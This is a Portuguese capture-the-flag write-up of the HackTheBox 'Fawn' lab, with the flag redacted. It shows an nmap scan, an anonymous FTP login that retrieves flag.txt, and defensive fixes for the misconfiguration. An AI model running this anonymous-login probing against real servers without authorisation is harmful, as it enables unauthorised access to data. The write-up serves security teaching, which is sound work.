# HackTheBox — Fawn (Starting Point)

**Dificuldade:** Very Easy · **OS:** Linux · **Categoria:** ftp · anonymous-login

## Recon

```
$ nmap -sT -Pn -p 21 <target>
PORT   STATE SERVICE
21/tcp open  ftp
```

Porta **21 (FTP)** aberta. Banner: `220 (vsFTPd 3.0.3)`.

## Exploração

FTP com **login anônimo** (`anonymous` / qualquer senha) — a flag está no diretório raiz:

```
$ ftp <target>
Name: anonymous
230 Login successful.
ftp> ls
-rw-r--r-- 1 0  0  32 Jun 04 2021 flag.txt
ftp> get flag.txt
```

Script da solução em [`fawn.py`](fawn.py) (usa `ftplib`):

```
$ python fawn.py <target>
=== flag.txt ===
********************************   (32 hex — redigida)
```

## Correção (defesa)

- **Desativar o acesso anônimo** no FTP se não for estritamente necessário.
- Não deixar arquivos sensíveis no diretório servido por FTP anônimo.
- Preferir **SFTP/FTPS**; FTP é texto puro.

Mesma lição da Meow: não houve exploit — foi **má configuração** (serviço acessível sem
autenticação). Reconhecimento simples (`nmap` + tentar `anonymous`) já resolve.
